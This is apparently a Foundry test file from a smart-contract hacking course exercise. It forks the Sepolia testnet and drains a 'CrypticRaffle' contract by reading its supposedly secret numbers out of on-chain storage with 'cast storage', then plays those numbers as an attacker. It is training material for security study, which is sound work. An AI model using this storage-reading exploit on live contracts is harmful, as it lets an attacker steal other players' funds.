// SCH Course Copyright Policy (C): DO-NOT-SHARE-WITH-ANYONE
// https://smartcontractshacking.com/#copyright-policy
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "forge-std/console.sol";

// Interface for the CrypticRaffle contract.
// Part of the solution.
interface ICrypticRaffle {
    function PARTICIPIATION_PRICE() external view returns (uint256);
    function playRaffle(uint8[3] calldata numbers) external payable;
    function deployRaffle(uint8[3] calldata numbers) external;
}

contract TestSOCD3 is Test {
    address constant CRYPTIC_RAFFLE = address(0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0);
    uint256 constant PARTICIPATION_PRICE = 0.01 ether;

    address attacker = makeAddr("attacker");
    address gambler1 = makeAddr("gambler1");
    address gambler2 = makeAddr("gambler2");

    uint256 attackerInitialBalance;
    ICrypticRaffle crypticRaffle;
    uint256 initialCrypticRaffleBalance;

    function setUp() public {
        /** SETUP, DON'T CHANGE */

        // Fork Sepolia Testnet at block 7483527
        vm.createSelectFork("https://sepolia.drpc.org", 7483527);

        // Set initial balances
        vm.deal(attacker, 0.01 ether);
        vm.deal(gambler1, 1 ether);
        vm.deal(gambler2, 1 ether);

        
        attackerInitialBalance = attacker.balance;
        console.log("Attacker initial balance: ", attackerInitialBalance);

        // Load CrypticRaffle Contract
        crypticRaffle = ICrypticRaffle(CRYPTIC_RAFFLE);

        // gambler1 is trying his strategy
		for (uint8 i = 0; i < 100; i++) {
            uint8[3] memory numbers;
            numbers[0] = i;
            numbers[1] = i + 20;
            numbers[2] = 100 - i;
            vm.prank(gambler1);
            crypticRaffle.playRaffle{ value: PARTICIPATION_PRICE }(numbers);
		}

        // gambler2 is trying his strategy
		for (uint8 i = 0; i < 100; i++) {
            uint8[3] memory numbers;
            numbers[0] = i + 1;
            numbers[1] = i + 2;
            numbers[2] = 0;
            vm.prank(gambler2);
            crypticRaffle.playRaffle{ value: PARTICIPATION_PRICE }(numbers);
		}

        initialCrypticRaffleBalance = address(crypticRaffle).balance;
        console.log("CrypticRaffle initial balance (pot): ", initialCrypticRaffleBalance);
    }

    function testCrypticRaffle() public {
        /** CODE YOUR SOLUTION HERE */
        //Get Storage Slots
        // We are llooking for the slot that contains the raffled numbers
        /*
        cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 0 -r $RPC_URL
0x000000000000000000000000f61a455d1788d2164bc2fb0c077b2e36732bc4b9
 cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 1 -r $RPC_URL
0x0000000000000000000000000000000000000000000000000000000000000001
cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 2 -r $RPC_URL
0x0000000000000000000000000000000000000000000000000000000000000000
cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 3 -r $RPC_URL
0x0000000000000000000000000000000000000000000000000000000000000001
cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 4 -r $RPC_URL
0x0000000000000000000000000000000000000000000000000000000000000000
cast storage 0x6c20A5B55613C1f1ccc3102Ec44288B15C6d2aE0 5 -r $RPC_URL
0x0000000000000000000000000000000000000000000000000000000000000000


        */
       //slot 4 or 5 constains no numbers yet, therefore the contract is not deployed
        //crypticRaffle.deployRaffle([42, 84, 126]);
        vm.prank(attacker);
        crypticRaffle.playRaffle{value: PARTICIPATION_PRICE}([222, 126, 71]);
        

        /** SUCCESS CONDITIONS */

        // No ETH in the cryptoRaffle contract
        uint256 currentCrypticRaffleBalance = address(crypticRaffle).balance;
        assertEq(currentCrypticRaffleBalance, 0);

        // Attacker was able to guess the numbers and get all the ETH
		// - 0.1 ETH for transaction fees
        uint256 currentAttackerBalance = attacker.balance;
        assertGt(currentAttackerBalance, attackerInitialBalance + initialCrypticRaffleBalance - PARTICIPATION_PRICE);
    }
}